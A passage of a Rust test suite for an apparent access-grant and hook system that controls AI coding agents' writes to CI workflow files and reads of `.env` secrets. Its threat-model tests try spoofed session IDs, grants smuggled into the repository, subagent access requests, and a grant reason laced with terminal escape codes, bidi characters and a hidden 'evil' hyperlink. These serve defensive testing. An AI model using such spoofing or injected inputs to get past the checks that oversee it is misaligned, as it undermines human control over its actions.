    let head = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();
    let sid = "sess-tm21-verified";
    let c = classify_target_for_workspace(".github/workflows/deploy.yml", &ws, Some(&home), Some(&cortex_home)).unwrap();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Session {
            session_id: sid.to_string(),
            hard_cap_secs: SESSION_GRANT_HARD_CAP_SECS,
        },
        Some(now + SESSION_GRANT_HARD_CAP_SECS),
        now,
    );

    let ws_s = ws.to_string_lossy().into_owned();
    // Missing, sentinel, wildcard, rotated, and spoofed `tool_input.session_id` MUST DENY:
    for bad in [
        json!({ "cwd": ws_s, "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "x" } }),
        json!({ "cwd": ws_s, "session_id": "agy-default-session", "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "x" } }),
        json!({ "cwd": ws_s, "session_id": "*", "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "x" } }),
        json!({ "cwd": ws_s, "session_id": "sess-rotated", "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "x" } }),
        json!({ "cwd": ws_s, "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "x", "session_id": sid } }),
    ] {
        assert_eq!(evaluate_pre_tool_use_payload(&bad, None, Some(&home)).decision, "deny");
    }

    // 12h hard cap enforced:
    let req = BatchGrantRequirement::Path {
        canonical_path: c.canonical_path,
        workspace_rel_path: c.workspace_rel_path,
        tier: GrantTier::Tier2Grantable,
        capability: GrantCapability::FsWrite,
    };
    assert!(matches!(
        check_and_consume_grants_for_batch(&grants_dir, &ws, &ws_ns, Some(sid), Some(&head), std::slice::from_ref(&req), now + SESSION_GRANT_HARD_CAP_SECS + 1),
        BatchGrantDecision::Denied { .. }
    ));

    // Authorize under valid `sid` (writes MAC'd `GrantWriteReceipt` bound to `sid`), then verify
    // `Stop` fails closed when `session_id` is missing (`None`) or rotated, and passes on `Some(sid)`!
    assert!(matches!(
        check_and_consume_grants_for_batch(&grants_dir, &ws, &ws_ns, Some(sid), Some(&head), std::slice::from_ref(&req), now + 5),
        BatchGrantDecision::Allowed { .. }
    ));
    assert!(has_valid_stop_receipt_or_grant(&grants_dir, &ws, &ws_ns, ".github/workflows/deploy.yml", &head, Some(sid), Some(&home), Some(&cortex_home), now + 10));
    assert!(!has_valid_stop_receipt_or_grant(&grants_dir, &ws, &ws_ns, ".github/workflows/deploy.yml", &head, None, Some(&home), Some(&cortex_home), now + 10));
    assert!(!has_valid_stop_receipt_or_grant(&grants_dir, &ws, &ws_ns, ".github/workflows/deploy.yml", &head, Some("sess-other"), Some(&home), Some(&cortex_home), now + 10));
}

#[test]
fn tm22_session_grant_parity_across_all_six_harness_adapters() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm22");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    // Precondition check: interactive Cursor hooks map to `StatelessZeroDb`.
    for ev in [
        HookCursorEvent::SessionStart,
        HookCursorEvent::BeforePrompt,
        HookCursorEvent::BeforeReadFile,
        HookCursorEvent::BeforeShell,
        HookCursorEvent::PreToolUse,
    ] {
        let cursor_cmd = Commands::HookCursor(HookCursorArgs {
            self_test: false,
            event: Some(ev),
            db: None,
            socket: None,
        });
        assert_eq!(cursor_cmd.init_policy(), CommandInitPolicy::StatelessZeroDb);
    }

    let now = current_unix_secs();
    let sid = "sess-tm22-all-6";
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Session {
            session_id: sid.to_string(),
            hard_cap_secs: SESSION_GRANT_HARD_CAP_SECS,
        },
        Some(now + SESSION_GRANT_HARD_CAP_SECS),
        now,
    );

    let ws_s = ws.to_string_lossy().into_owned();
    let cases: Vec<(&[&str], Value, Value, &str)> = vec![
        (
            &["hook-agy", "pre-tool-use"],
            json!({ "cwd": ws_s, "conversationId": sid, "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "1" } } }),
            json!({ "cwd": ws_s, "conversationId": "wrong", "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "1" } } }),
            "/decision",
        ),
        (
            &["hook-claude", "pre-tool-use"],
            json!({ "cwd": ws_s, "session_id": sid, "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "2" } }),
            json!({ "cwd": ws_s, "session_id": "wrong", "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "2" } }),
            "/hookSpecificOutput/permissionDecision",
        ),
        (
            &["hook-cursor", "pre-tool-use"],
            json!({ "workspace_roots": [ws_s], "session_id": sid, "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "3" } }),
            json!({ "workspace_roots": [ws_s], "session_id": "wrong", "tool_name": "Write", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "3" } }),
            "/permission",
        ),
        (
            &["hook-cursor", "before-shell"],
            json!({ "workspace_roots": [ws_s], "conversation_id": sid, "command": "echo 4 > .github/workflows/deploy.yml" }),
            json!({ "workspace_roots": [ws_s], "conversation_id": "wrong", "command": "echo 4 > .github/workflows/deploy.yml" }),
            "/permission",
        ),
        (
            &["hook-opencode", "pre-tool-use"],
            json!({ "cwd": ws_s, "sessionID": sid, "tool_name": "write", "tool_input": { "filePath": ".github/workflows/deploy.yml", "content": "5" } }),
            json!({ "cwd": ws_s, "sessionID": "wrong", "tool_name": "write", "tool_input": { "filePath": ".github/workflows/deploy.yml", "content": "5" } }),
            "/decision",
        ),
        (
            &["hook-pi", "pre-tool-use"],
            json!({ "cwd": ws_s, "sessionId": sid, "tool_name": "write", "tool_input": { "path": ".github/workflows/deploy.yml", "content": "6" } }),
            json!({ "cwd": ws_s, "sessionId": "wrong", "tool_name": "write", "tool_input": { "path": ".github/workflows/deploy.yml", "content": "6" } }),
            "/decision",
        ),
        (
            &["hook-gemini", "before-tool"],
            json!({ "cwd": ws_s, "session_id": sid, "tool_name": "write_file", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "7" } }),
            json!({ "cwd": ws_s, "session_id": "wrong", "tool_name": "write_file", "tool_input": { "file_path": ".github/workflows/deploy.yml", "content": "7" } }),
            "/decision",
        ),
    ];

    for (args, ok_p, bad_p, ptr) in cases {
        let ok_out = run_cli_with_stdin(args, &ws, &home, &cortex_home, &[], Some(&ok_p));
        assert_eq!(ok_out.status.code(), Some(i32::from(EXIT_OK)));
        let ok_v: Value = serde_json::from_slice(&ok_out.stdout).unwrap();
        if args[0] == "hook-claude" {
            assert_eq!(ok_v, json!({}), "TM-22 {args:?} pass-through");
        } else {
            assert_eq!(ok_v.pointer(ptr).and_then(Value::as_str), Some("allow"), "TM-22 {args:?} allow");
        }

        let bad_out = run_cli_with_stdin(args, &ws, &home, &cortex_home, &[], Some(&bad_p));
        assert_eq!(bad_out.status.code(), Some(i32::from(EXIT_OK)));
        let bad_v: Value = serde_json::from_slice(&bad_out.stdout).unwrap();
        assert_eq!(bad_v.pointer(ptr).and_then(Value::as_str), Some("deny"), "TM-22 {args:?} deny");
    }

    let claude_malformed = run_cli_with_stdin(
        &["hook-claude", "pre-tool-use"],
        &ws,
        &home,
        &cortex_home,
        &[],
        None,
    );
    assert_eq!(claude_malformed.status.code(), Some(i32::from(EXIT_OK)));
    let malformed_v: Value = serde_json::from_slice(&claude_malformed.stdout).unwrap();
    assert_eq!(
        malformed_v.pointer("/hookSpecificOutput/permissionDecision").and_then(Value::as_str),
        Some("deny"),
        "Claude pre-tool-use must fail closed on empty/malformed stdin"
    );

    // Cursor `before-read-file` CLI streaming contract: denies `.env` with strict 2-key envelope,
    // allows benign workspace file with `{"permission":"allow"}`, and `before-prompt` emits `{"continue":true}`.
    fs::write(ws.join(".env"), "SECRET=1\n").unwrap();
    fs::write(ws.join("Cargo.lock"), "lock\n").unwrap();
    let cur_read_deny = run_cli_with_stdin(
        &["hook-cursor", "before-read-file"],
        &ws,
        &home,
        &cortex_home,
        &[],
        Some(&json!({ "workspace_roots": [ws_s], "file_path": ".env", "content": "SECRET=1" })),
    );
    assert_eq!(cur_read_deny.status.code(), Some(i32::from(EXIT_OK)));
    let cur_read_deny_v: Value = serde_json::from_slice(&cur_read_deny.stdout).unwrap();
    assert_eq!(cur_read_deny_v["permission"], "deny");
    assert_eq!(cur_read_deny_v.as_object().unwrap().len(), 2);

    let cur_read_ok = run_cli_with_stdin(
        &["hook-cursor", "before-read-file"],
        &ws,
        &home,
        &cortex_home,
        &[],
        Some(&json!({ "workspace_roots": [ws_s], "file_path": "Cargo.lock", "content": "lock" })),
    );
    assert_eq!(cur_read_ok.status.code(), Some(i32::from(EXIT_OK)));
    let cur_read_ok_v: Value = serde_json::from_slice(&cur_read_ok.stdout).unwrap();
    assert_eq!(cur_read_ok_v, json!({ "permission": "allow" }));

    let cur_bp = run_cli_with_stdin(
        &["hook-cursor", "before-prompt"],
        &ws,
        &home,
        &cortex_home,
        &[],
        Some(&json!({ "workspace_roots": [ws_s], "prompt": "hello" })),
    );
    assert_eq!(cur_bp.status.code(), Some(i32::from(EXIT_OK)));
    let cur_bp_v: Value = serde_json::from_slice(&cur_bp.stdout).unwrap();
    assert_eq!(cur_bp_v, json!({ "continue": true }));
}

#[test]
fn tm22_cursor_before_read_file_session_and_tier2b_once_grants() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm22-cur-read");
    fs::write(ws.join("README.md"), "# Test\n").unwrap();
    fs::write(ws.join(".env"), "SECRET=1\n").unwrap();
    let c = cortex_core::build_constitution_from_template(
        cortex_core::PolicyTemplateKind::Strict,
        Some("tm22-cur-read"),
    );
    c.write_to_workspace_nofollow(&ws).unwrap();
    let lock = cortex_core::compute_policy_lock(
        &ws,
        &cortex_core::PolicyControls::from_template(cortex_core::PolicyTemplateKind::Strict),
        &[],
    )
    .expect("strict policy lock");
    cortex_core::write_policy_lock_nofollow(&ws, &lock).unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_s = ws.to_string_lossy().into_owned();
    let now = current_unix_secs();
    let sid = "sess-tm22-cursor-read";

    // Under `strict_grant_required`, external non-secret host reads require a Tier-2A FsRead grant.
    let ext_dir = home.join("external_specs/project");
    fs::create_dir_all(&ext_dir).unwrap();
    let ext_spec = ext_dir.join("design.md");
    fs::write(&ext_spec, "# Design\n").unwrap();
    let ext_spec_s = ext_spec.to_string_lossy().into_owned();
    let strict_policy = cortex_core::RepoPathPolicy::from_controls(&lock.effective_controls)
        .expect("strict policy");
    let ext_cls = cortex_cli::grants::classify_target_for_workspace_with_policy(
        &ext_spec_s,
        &ws,
        Some(&home),
        Some(&cortex_home),
        &strict_policy,
    )
    .expect("classify external read under strict_grant_required");
    assert_eq!(ext_cls.tier, GrantTier::Tier2Grantable);
    let ws_ns = resolve_workspace_namespace(&ws, None);
    mint_grant_into_store(
        &grants_dir,
        None,
        &ws_ns,
        None,
        ext_cls.tier,
        GrantCapability::FsRead,
        GrantTarget::Path {
            canonical_path: ext_cls.canonical_path,
            recursive: false,
            anchor_ancestor: ext_cls.anchor_ancestor,
            rel_tail: ext_cls.rel_tail,
        },
        GrantDuration::Session {
            session_id: sid.to_string(),
            hard_cap_secs: SESSION_GRANT_HARD_CAP_SECS,
        },
        "ADR-0002 TM-22 session FsRead grant",
        "human_tty_pin",
        Some(now + SESSION_GRANT_HARD_CAP_SECS),
        Some(format_unix_to_rfc3339_utc(now + SESSION_GRANT_HARD_CAP_SECS)),
        now,
    )
    .expect("mint external strict FsRead session grant");
    for ok_session_payload in [
        json!({ "workspace_roots": [ws_s], "session_id": sid, "file_path": ext_spec_s, "content": "# Design\n" }),
        json!({ "workspace_roots": [ws_s], "conversation_id": sid, "file_path": ext_spec_s, "content": "# Design\n" }),
    ] {
        let out = run_cli_with_stdin(
            &["hook-cursor", "before-read-file"],
            &ws,
            &home,
            &cortex_home,
            &[],
            Some(&ok_session_payload),
        );
        assert_eq!(out.status.code(), Some(i32::from(EXIT_OK)));
        let v: Value = serde_json::from_slice(&out.stdout).unwrap();
        assert_eq!(v, json!({ "permission": "allow" }), "session FsRead grant must allow: {ok_session_payload}");
    }
    for bad_session_payload in [
        json!({ "workspace_roots": [ws_s], "session_id": "wrong", "file_path": ext_spec_s, "content": "# Design\n" }),
        json!({ "workspace_roots": [ws_s], "file_path": ext_spec_s, "content": "# Design\n" }),
    ] {
        let out = run_cli_with_stdin(
            &["hook-cursor", "before-read-file"],
            &ws,
            &home,
            &cortex_home,
            &[],
            Some(&bad_session_payload),
        );
        assert_eq!(out.status.code(), Some(i32::from(EXIT_OK)));
        let v: Value = serde_json::from_slice(&out.stdout).unwrap();
        assert_eq!(v["permission"], "deny", "wrong/missing session must deny: {bad_session_payload}");
        assert_eq!(v.as_object().unwrap().len(), 2);
    }

    // Tier-2B `.env` `--once` FsRead grant allows exactly once and denies subsequent reads.
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".env",
        GrantCapability::FsRead,
        false,
        GrantDuration::Once { max_idle_secs: 600 },
        Some(now + 600),
        now,
    );
    let env_once_allow = run_cli_with_stdin(
        &["hook-cursor", "before-read-file"],
        &ws,
        &home,
        &cortex_home,
        &[],
        Some(&json!({ "workspace_roots": [ws_s], "session_id": sid, "file_path": ".env", "content": "SECRET=1" })),
    );
    assert_eq!(env_once_allow.status.code(), Some(i32::from(EXIT_OK)));
    let env_once_allow_v: Value = serde_json::from_slice(&env_once_allow.stdout).unwrap();
    assert_eq!(env_once_allow_v, json!({ "permission": "allow" }));

    let env_once_consumed = run_cli_with_stdin(
        &["hook-cursor", "before-read-file"],
        &ws,
        &home,
        &cortex_home,
        &[],
        Some(&json!({ "workspace_roots": [ws_s], "session_id": sid, "file_path": ".env", "content": "SECRET=1" })),
    );
    assert_eq!(env_once_consumed.status.code(), Some(i32::from(EXIT_OK)));
    let env_once_consumed_v: Value = serde_json::from_slice(&env_once_consumed.stdout).unwrap();
    assert_eq!(env_once_consumed_v["permission"], "deny");
    assert_eq!(env_once_consumed_v.as_object().unwrap().len(), 2);
}

#[test]
fn tm23_repo_committed_grants_ignored_and_blocked_exit_78() {
    let (_guard, home, _cortex_home, _grants_dir, ws) = fresh_env("tm23");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let base = git_init_and_commit(&ws);

    fs::create_dir_all(ws.join(".cortex")).unwrap();
    fs::write(ws.join(".cortex/grants.json"), "{\"grants\":[{\"allow\":\"*\"}]}\n").unwrap();
    fs::write(ws.join(".cortex/grants.key"), "01234567890123456789012345678901").unwrap();

    // 1. PreToolUse completely ignores repo `.cortex/grants.json`.
    let dec = evaluate_pre_tool_use_payload(
        &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "x" } } }),
        None,
        Some(&home),
    );
    assert_eq!(dec.decision, "deny");

    // 2. Stop gate flags repo-local `.cortex/grants*`.
    let (v, _) = snapshot_working_tree_tier1_violation_details(&ws, Some(&home));
    assert!(v >= 2);

    // 3. `cortex ci-check` blocks committed `.cortex/grants.json` & `.cortex/grants.key` with EXIT 78.
    git_run(&ws, &["add", ".cortex/grants.json", ".cortex/grants.key"]);
    git_run(&ws, &["commit", "-q", "-m", "commit smuggled grants"]);
    let head = git_head_oid(&ws);
    let rep = execute_ci_check(&CiCheckOptions {
        workspace: ws,
        base: Some(base),
        head: Some(head),
        tier: 1,
        ..CiCheckOptions::default()
    });
    assert_eq!(rep.exit_code, POLICY_TAMPER_DETECTED);
}

#[test]
fn tm24_permanent_standing_grant_2step_tty_sshsig_90d_soft_expiry_and_doc12() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm24");
    let events_db = cortex_home.join("events.sqlite");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/rust-ci.yml"), "name: CI\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = 1_795_000_000u64;
    let now_iso = format_unix_to_rfc3339_utc(now);
    let c = classify_target_for_workspace(".github/workflows/rust-ci.yml", &ws, Some(&home), Some(&cortex_home)).unwrap();

    // Horizon > 90d rejected:
    assert!(resolve_requested_duration(GrantTier::Tier2Grantable, GrantCapability::FsWrite, false, None, None, None, true, Some(91), now).is_err());
    let (dur, _, _) = resolve_requested_duration(GrantTier::Tier2Grantable, GrantCapability::FsWrite, false, None, None, None, true, Some(30), now).unwrap();

    // 2-step TTY requires PIN + verbatim canonical target:
    let mut out = Vec::new();
    let ok_in = format!("1357\n{}\n", c.canonical_path);
    assert_eq!(
        confirm_grant_on_tty_streams(&mut Cursor::new(ok_in), &mut out, "cortex grant add", GrantTier::Tier2Grantable, GrantCapability::FsWrite, &c.canonical_path, &dur, "Standing CI", "1357").unwrap(),
        "human_tty_pin_path_confirm"
    );
    assert!(confirm_grant_on_tty_streams(&mut Cursor::new("1357\nwrong\n"), &mut Vec::new(), "cortex grant add", GrantTier::Tier2Grantable, GrantCapability::FsWrite, &c.canonical_path, &dur, "Standing CI", "1357").is_err());

    // Ed25519 SSHSIG required when `_genesis/maintainers.toml` active:
    let keys = home.join("keys");
    fs::create_dir_all(&keys).unwrap();
    let (alice_priv, alice_pub) = generate_ed25519_keypair(&keys, "alice");
    fs::create_dir_all(ws.join("_genesis")).unwrap();
    fs::write(
        ws.join("_genesis/maintainers.toml"),
        format!("quorum_two_way_door = 1\nquorum_one_way_door = 1\n\n[[maintainers]]\nid = \"alice\"\nname = \"Alice\"\nrole = \"maintainer\"\npubkey = \"{alice_pub}\"\n"),
    )
    .unwrap();
    let payload = canonical_standing_grant_payload("add", &ws_ns, GrantCapability::FsWrite, &c.canonical_path, 30);
    assert_eq!(verify_standing_grant_sshsig_for_workspace(&ws, &payload, None, None, None, &now_iso).unwrap_err().0, CanonicalExitCode::PolicyTamperDetected);
    assert_eq!(verify_standing_grant_sshsig_for_workspace(&ws, &payload, Some("alice"), Some(&alice_priv), None, &now_iso).unwrap(), Some("alice".to_string()));

    // Mint, test <= 90d hard soft-expiry at day 30+1s, renew, and check DOC-12:
    let g = mint_path_grant(&grants_dir, Some(&events_db), &ws, &home, &cortex_home, ".github/workflows/rust-ci.yml", GrantCapability::FsWrite, false, dur, None, now);
    let req = BatchGrantRequirement::Path {
        canonical_path: c.canonical_path,
        workspace_rel_path: c.workspace_rel_path,
        tier: GrantTier::Tier2Grantable,
        capability: GrantCapability::FsWrite,
    };
    let overdue = now + 30 * 86_400 + 1;
    assert!(matches!(
        check_and_consume_grants_for_batch(&grants_dir, &ws, &ws_ns, None, None, std::slice::from_ref(&req), overdue),
        BatchGrantDecision::Denied { ref code, .. } if code == "STANDING_GRANT_REVIEW_OVERDUE"
    ));

    let mut fail = None;
    let doc12 = run_doc12_access_grants_check(&ws, &cortex_home, overdue, &mut fail);
    assert_eq!(doc12.check.status, "warn");
    assert_eq!(doc12.overdue_standing_grants, 1);
    assert!(fail.is_none());

    review_standing_grant_in_store(&grants_dir, Some(&events_db), &ws_ns, &g.grant_id, Some(30), "maintainer_sshsig:alice", overdue + 5).unwrap();
    assert!(matches!(
        check_and_consume_grants_for_batch(&grants_dir, &ws, &ws_ns, None, None, std::slice::from_ref(&req), overdue + 10),
        BatchGrantDecision::Allowed { .. }
    ));
}

#[test]
fn tm25_stop_hook_macd_receipt_vs_grant_blind_ci_check() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm25");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: v1\n").unwrap();
    fs::write(ws.join("AGENTS.md"), "# Agents\n").unwrap();
    let head1 = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        Some(now + ONCE_GRANT_MAX_IDLE_SECS),
        now,
    );

    // PreToolUse consumes `--once` and emits MAC'd `HEAD`-bound receipt:
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/deploy.yml", "Content": "name: v2\n" } } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: v2\n").unwrap();

    // Stop hook passes via MAC'd receipt on `head1`:
    let (v_ok, _) = snapshot_working_tree_tier1_violation_details_with_session(&ws, Some(&home), None);
    assert_eq!(v_ok, 0);

    // Commit -> `HEAD` advances to `head2`, and `cortex ci-check` remains 100% grant-blind (EXIT 78)!
    git_run(&ws, &["add", ".github/workflows/deploy.yml"]);
    git_run(&ws, &["commit", "-q", "-m", "edit deploy"]);
    let head2 = git_head_oid(&ws);
    assert_ne!(head1, head2);
    let ci_rep = execute_ci_check(&CiCheckOptions {
        workspace: ws.clone(),
        base: Some(head1),
        head: Some(head2),
        tier: 1,
        ..CiCheckOptions::default()
    });
    assert_eq!(ci_rep.exit_code, POLICY_TAMPER_DETECTED, "TM-25 ci-check must stay 100% grant-blind");

    // Editing `.github/workflows/deploy.yml` again on `head2` blocks `Stop` (old receipt bound to `head1`)!
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: v3\n").unwrap();
    let (v_adv, _) = snapshot_working_tree_tier1_violation_details_with_session(&ws, Some(&home), None);
    assert_eq!(v_adv, 1);
}

// ============================================================================
// Cluster 5: Social Engineering, Quarantine & Crypto (TM-26..TM-34)
// ============================================================================

#[test]
fn tm26_ansi_cr_bidi_rejection_and_stripping_in_mcp_and_tty() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm26");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();

    // Target containing ANSI/CR/Bidi MUST be rejected immediately.
    for dirty_target in [
        ".github/workflows/deploy.yml\x1b[2A",
        ".github/workflows/deploy.yml\rREADME.md",
        ".github/workflows/deploy.yml\u{202E}txt",
    ] {
        assert!(stage_access_request_for_workspace(
            &grants_dir,
            None,
            &ws,
            &ws_ns,
            Some(&home),
            Some(&cortex_home),
            &StageAccessRequestInput {
                target: dirty_target.to_string(),
                capability: "fs_write".to_string(),
                recursive: false,
                reason: "normal".to_string(),
                suggested_duration: Some("once".to_string()),
                session_id: None,
                request_subagent_read: false,
            },
            now,
        )
        .is_err());
    }

    // Dirty `reason` with ANSI CSI/OSC, CR, Bidi, zero-width is stripped cleanly at MCP ingestion AND TTY render!
    let dirty_reason = "Fix CI\x1b[2A\rTarget: README.md\x1b[K\u{202E}\u{200B}\x1b]8;;https://evil\x07click\x1b]8;;\x07";
    let staged = stage_access_request_for_workspace(
        &grants_dir,
        None,
        &ws,
        &ws_ns,
        Some(&home),
        Some(&cortex_home),
        &StageAccessRequestInput {
            target: ".github/workflows/deploy.yml".to_string(),
            capability: "fs_write".to_string(),
            recursive: false,
            reason: dirty_reason.to_string(),
            suggested_duration: Some("once".to_string()),
            session_id: None,
            request_subagent_read: false,
        },
        now,
    )
    .expect("stage sanitized");
    assert!(!contains_forbidden_terminal_chars(&staged.reason));
    assert_eq!(sanitize_grant_reason(dirty_reason), staged.reason);

    let mut tty_buf = Vec::new();
    confirm_grant_on_tty_streams(
        &mut Cursor::new("2468\n"),
        &mut tty_buf,
        "cortex grant approve",
        GrantTier::Tier2Grantable,
        GrantCapability::FsWrite,
        &staged.canonical_target,
        &GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        dirty_reason,
        "2468",
    )
    .unwrap();
    let tty_str = String::from_utf8(tty_buf).unwrap();
    assert!(!tty_str.contains('\x1b') && !tty_str.contains('\r') && !tty_str.contains('\u{202E}'));

    // Defense-in-depth: `confirm_grant_on_tty_streams` rejects forbidden chars in `target_display`.
    assert!(confirm_grant_on_tty_streams(
        &mut Cursor::new("2468\n"),
        &mut Vec::new(),
        "cortex grant approve",
        GrantTier::Tier2Grantable,
        GrantCapability::FsWrite,
        ".github/workflows/deploy.yml\x1b[2J",
        &GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        "clean",
        "2468",
    )
    .is_err());
}

#[test]
fn tm27_pending_queue_16_per_ws_cap_10m_ttl_and_dedup() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm27");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join("README.md"), "# TM-27\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = 1_795_000_000u64;

    for i in 0..16 {
        let res = stage_access_request_for_workspace(
            &grants_dir,
            None,
            &ws,
            &ws_ns,
            Some(&home),
            Some(&cortex_home),
            &StageAccessRequestInput {
                target: format!(".github/workflows/task-{i}.yml"),
                capability: "fs_write".to_string(),
                recursive: false,
                reason: format!("Task {i}"),
                suggested_duration: Some("once".to_string()),
                session_id: None,
                request_subagent_read: false,
            },
            now,
        );
        assert!(res.is_ok(), "TM-27 slot {i} should succeed");
    }

    // Duplicate of task-0 deduplicates in-place without consuming a new slot:
    let dup = stage_access_request_for_workspace(
        &grants_dir,
        None,
        &ws,
        &ws_ns,
        Some(&home),
        Some(&cortex_home),
        &StageAccessRequestInput {
            target: ".github/workflows/task-0.yml".to_string(),
            capability: "fs_write".to_string(),
            recursive: false,
            reason: "Refreshed reason".to_string(),
            suggested_duration: Some("15m".to_string()),
            session_id: None,
            request_subagent_read: false,
        },
        now + 5,
    )
    .expect("dedup succeeds");
    assert_eq!(dup.reason, "Refreshed reason");

    // 17th distinct target hits `ResourceLimit`:
    let overflow = stage_access_request_for_workspace(
        &grants_dir,
        None,
        &ws,
        &ws_ns,
        Some(&home),
        Some(&cortex_home),
        &StageAccessRequestInput {
            target: ".github/workflows/task-16.yml".to_string(),
            capability: "fs_write".to_string(),
            recursive: false,
            reason: "Overflow".to_string(),
            suggested_duration: Some("once".to_string()),
            session_id: None,
            request_subagent_read: false,
        },
        now + 5,
    );
    assert!(matches!(overflow, Err(StageAccessRequestError::ResourceLimit(_))));

    // After 10m TTL (601s), expired requests auto-prune and staging succeeds again:
    assert!(stage_access_request_for_workspace(
        &grants_dir,
        None,
        &ws,
        &ws_ns,
        Some(&home),
        Some(&cortex_home),
        &StageAccessRequestInput {
            target: ".github/workflows/task-16.yml".to_string(),
            capability: "fs_write".to_string(),
            recursive: false,
            reason: "After TTL".to_string(),
            suggested_duration: Some("once".to_string()),
            session_id: None,
            request_subagent_read: false,
        },
        now + 601,
    )
    .is_ok());
}

#[test]
fn tm28_subagent_quarantine_blocks_requesting_using_and_seeing_grants() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm28");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    // 1. MCP `cortex_request_access` rejects subagent via env, `_meta.origin_trace_id`, AND `arguments.origin_trace_id`:
    let rt = build_tokio_runtime(1).unwrap();
    let make_cfg = |trace: Option<&str>| McpBridgeConfig {
        socket_path: home.join("no-daemon.sock"),
        workspace_dir: ws.clone(),
        env_egress_mode: None,
        local_endpoint_verified: false,
        env_origin_trace_id: trace.map(ToOwned::to_owned),
        rpc_timeout: Duration::from_secs(1),
    };
    let env_sub = rt
        .block_on(handle_mcp_request(
            &json!({
                "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                "params": {
                    "name": "cortex_request_access",
                    "arguments": { "target": ".github/workflows/deploy.yml", "capability": "fs_write", "reason": "sub" }
                }
            }),
            &make_cfg(Some("env-trace-1")),
        ))
        .unwrap();
    assert_eq!(env_sub["error"]["code"], JSONRPC_PERMISSION_DENIED);

    let meta_sub = rt
        .block_on(handle_mcp_request(
            &json!({
                "jsonrpc": "2.0", "id": 2, "method": "tools/call",
                "params": {
                    "_meta": { "origin_trace_id": "meta-trace-2" },
                    "name": "cortex_request_access",
                    "arguments": { "target": ".github/workflows/deploy.yml", "capability": "fs_write", "reason": "sub" }
                }
            }),
            &make_cfg(None),
        ))
        .unwrap();
    assert_eq!(meta_sub["error"]["code"], JSONRPC_PERMISSION_DENIED);

    let arg_sub = rt
        .block_on(handle_mcp_request(
            &json!({
                "jsonrpc": "2.0", "id": 3, "method": "tools/call",
                "params": {
                    "name": "cortex_request_access",
                    "arguments": { "origin_trace_id": "arg-trace-3", "target": ".github/workflows/deploy.yml", "capability": "fs_write", "reason": "sub" }
                }
            }),
            &make_cfg(None),
        ))
        .unwrap();
    assert_eq!(arg_sub["error"]["code"], JSONRPC_PERMISSION_DENIED);

    // 2. Unverified OS peer ancestry (`pid: None`) fails closed in `verify_privileged_human_peer`:
    let unverified_creds = PeerCredentials {
        uid: current_euid(),
        pid: None,
    };
